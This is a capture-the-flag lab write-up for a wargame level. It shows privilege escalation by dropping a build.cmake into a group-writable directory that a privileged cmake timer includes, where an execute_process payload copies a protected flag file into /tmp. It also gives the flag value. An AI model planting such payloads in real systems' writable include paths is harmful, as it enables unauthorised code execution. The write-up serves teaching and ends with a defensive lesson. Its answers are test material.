# level03 — CMake include injection via a writable workspace

## Flag
b209ea91ad7a5c2a0b0f4e195ca4

## Context
- A systemd timer (burbclave.timer) runs every minute, as flag03:
  ExecStart=/usr/bin/cmake -P /opt/snowcrash/level03/CMakeLists.txt
- CMakeLists.txt reads /etc/burbclave/burbclave.conf (not readable by us),
  builds a path from runtime_base + workspace, then:
  include(${RESOLVED_BUILD_PATH}/build.cmake)   # include() EXECUTES that file
- /etc/burbclave is not readable, but /var/lib/burbclave/staging is
  group-writable (group burbclave) and is the resolved path.
  build.cmake did not exist yet.

## Walkthrough
id
find / -user flag03 2>/dev/null | grep -v -e /proc -e /sys
cat /opt/snowcrash/level03/CMakeLists.txt

# who runs cmake, and when?
systemctl list-timers --all | grep -i burbclave
systemctl cat burbclave.service burbclave.timer
# -> every minute, as flag03

# the writable include path
ls -la /var/lib/burbclave/
ls -la /var/lib/burbclave/staging/

# drop a build.cmake that flag03 will include + execute
cat > /var/lib/burbclave/staging/build.cmake << 'PAYLOAD'
execute_process(COMMAND sh -c "cat /home/flag03/.flag > /tmp/flag03.txt; chmod 666 /tmp/flag03.txt")
PAYLOAD

sleep 60
cat /tmp/flag03.txt
# -> b209ea91ad7a5c2a0b0f4e195ca4

# cleanup
rm /var/lib/burbclave/staging/build.cmake

ssh level04@localhost -p 4242

## Security lesson
Never include or execute code from a path that unprivileged users can write to.
A privileged build/automation step must only read from trusted, locked-down
locations.
